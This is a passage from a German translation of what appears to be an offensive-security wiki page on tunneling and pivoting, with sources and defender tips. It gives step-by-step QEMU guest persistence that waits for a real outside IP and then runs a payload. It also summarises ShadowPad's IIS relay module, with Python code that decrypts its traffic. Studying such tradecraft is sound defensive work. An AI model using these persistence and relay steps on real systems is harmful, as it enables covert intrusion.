Bei Ausführung des Skripts mit `cscript.exe //B update.vbs` bleibt das Fenster verborgen.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Persistenz im Gast

Der beschriebene Vorfall schildert Persistenz im zustandslosen Tiny-Core-Gast über `/opt/bootlocal.sh` und `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Nutzlast nach `/opt/123.out` ablegen  
2. An `/opt/bootlocal.sh` anhängen:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. `home/tc` und `opt` zu `/opt/filetool.lst` hinzufügen, damit die Nutzlast beim Herunterfahren in `mydata.tgz` gepackt wird.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Überlegungen zur Telemetrie

• Auf dem Host sind weiterhin der QEMU-Prozess, das qcow2-Image und alle vom Host weitergeleiteten Listener sichtbar.
• Prozessscans, die nur den Host erfassen, untersuchen möglicherweise keine Gastprozesse. Virtualisierung garantiert jedoch keine Umgehung; Netzwerk-, QEMU- und Image-Telemetriedaten können sie weiterhin offenlegen.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Tipps für Verteidiger

• Bei **unerwarteten QEMU-/VirtualBox-/KVM-Binärdateien** in benutzerbeschreibbaren Pfaden Alarm auslösen.  
• Ausgehende Verbindungen blockieren, die von `qemu-system*.exe` ausgehen.  
• Nach seltenen Ports suchen, die unmittelbar nach dem Start von QEMU auf Verbindungen warten (2222, 10022, …).

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>IIS-/HTTP.sys-Relay-Knoten über `HttpAddUrl` (ShadowPad)

Check Point beschreibt das IIS-Modul von ShadowPad als Mittel, um kompromittierte Webserver am Netzwerkrand durch das Binden von URL-Präfixen über `HttpAddUrl` in Backdoor- und Relay-Knoten zu verwandeln.<sup>[[3]](#references)</sup>

Derselbe Bericht erläutert die unten zusammengefassten Standardeinstellungen, Wildcard-Listener, Paketentschlüsselung, Relay-Warteschlangen und Debug-Telemetrie.<sup>[[3]](#references)</sup>

* **Standardeinstellungen** – fehlen Werte in der JSON-Konfiguration des Moduls, greift es auf plausible IIS-Standardeinstellungen zurück (`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`). So beantwortet IIS gutartigen Datenverkehr mit der richtigen Kennzeichnung.
* **Wildcard-Abfangen** – die Operatoren geben eine durch Semikolons getrennte Liste von URL-Präfixen an (Wildcards in Host und Pfad). Das Modul ruft für jeden Eintrag `HttpAddUrl` auf, sodass HTTP.sys passende Anfragen an den bösartigen Handler weiterleitet; nicht passende Anfragen werden wie gewohnt von IIS verarbeitet.
* **Verschlüsseltes erstes Paket** – die ersten beiden Bytes des Anfrageinhalts enthalten den Startwert für einen benutzerdefinierten 32-Bit-PRNG. Jedes nachfolgende Byte wird vor der Protokollanalyse mit dem erzeugten Schlüsselstrom per XOR verknüpft:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **Relay-Orchestrierung** – das Modul verwaltet zwei Listen: „Server“ (Upstream-Knoten) und „Clients“ (nachgelagerte Implantate). Einträge werden entfernt, wenn innerhalb von etwa 30 Sekunden kein Heartbeat eingeht. Sind beide Listen nicht leer, verbindet es den ersten funktionsfähigen Server mit dem ersten funktionsfähigen Client und leitet einfach Bytes zwischen ihren Sockets weiter, bis eine Seite die Verbindung schließt.
* **Debug-Telemetrie** – optionale Protokollierung erfasst für jede Verbindung die Quell-IP, die Ziel-IP und die insgesamt weitergeleiteten Bytes. Ermittler nutzten diese Spuren, um das ShadowPad-Netzwerk über mehrere Opfer hinweg zu rekonstruieren.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>Weitere Tools zum Prüfen

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Im Schatten verborgen: verdeckte Tunnel durch QEMU-Virtualisierung](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – Vor ToolShell: Einblicke in die früheren Ransomware-Aktivitäten von Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – Im Inneren von Ink Dragon: Das Relay-Netzwerk und die Abläufe einer verdeckten Offensivoperation aufgedeckt](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM-README](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmap-Referenzhandbuch: Umgehung von Firewall-/IDS-Beschränkungen](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD-ssh-Handbuch](https://man.openbsd.org/ssh)
- [7] [OpenBSD-sshd_config-Handbuch](https://man.openbsd.org/sshd_config)
- [8] [OpenSSH 9.6 – Versionshinweise](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle-README](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Pivoting mit Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Dokumentation zum Metasploit-socks_proxy-Modul](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Dokumentation zum Metasploit-autoroute-Modul](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: SOCKS-Proxy](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: Reverse-Portweiterleitung](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg-README](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel-README](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng-Schnellstart](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng-Listener](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng-Localhost](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot-README-Datei](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socat-Handbuch](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY-Plink-Handbuch](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTY-Befehlszeilenoptionen](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft-netsh-Befehl für interface portproxy](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP-README-Datei](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Proxifier-Dokumentation](https://www.proxifier.com/docs/win-v4/)
- [27] [Proxifier-Proxy-Regeln](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN-2.7-Handbuch](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP-README-Datei](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine-README-Datei](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2-README-Datei](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell-README-Datei](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng-README-Datei](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: Domänennamen – Implementierung und Spezifikation](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng-README-Datei](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrok-Agent-CLI](https://ngrok.com/docs/agent/cli)
- [40] [ngrok-Webinspektionsoberfläche](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok-Virtual-Hosts](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok-Agent-Konfiguration v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Übersicht über Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Ursprungsparameter von Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Einrichtung von Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Konfigurationsdatei von Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Ausführungsparameter von Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frp-Konzepte](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSH-Tunnel-Gateway](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Dokumentation zur QEMU-Netzwerkfunktion](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel-README](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Quellcode-Repository von NetSPI BOFScale](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: ein CDN-Fronted-Tailnet aus einem BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn – Dev Tunnels-CLI-Befehle](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket – atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT: GhostContainer und Tunneling](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs – ClingSTUN-Linux-Backdoor missbraucht öffentliche STUN-Infrastruktur](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 – Session Traversal Utilities for NAT (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 – Verhaltensanforderungen an NAT für Unicast-UDP](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat-README](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes – Kothamine-Malware nutzt Tailscales Tailcat, um der Netzwerkerkennung zu entgehen](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack-README](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasil-Konfiguration: Verbindung zu Peers](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil-FAQ: Anonymität und Peering](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: Yggdrasil-fähige Backdoor MythicRatatoskr](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research – Nicht alles, was glänzt, ist Gold](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
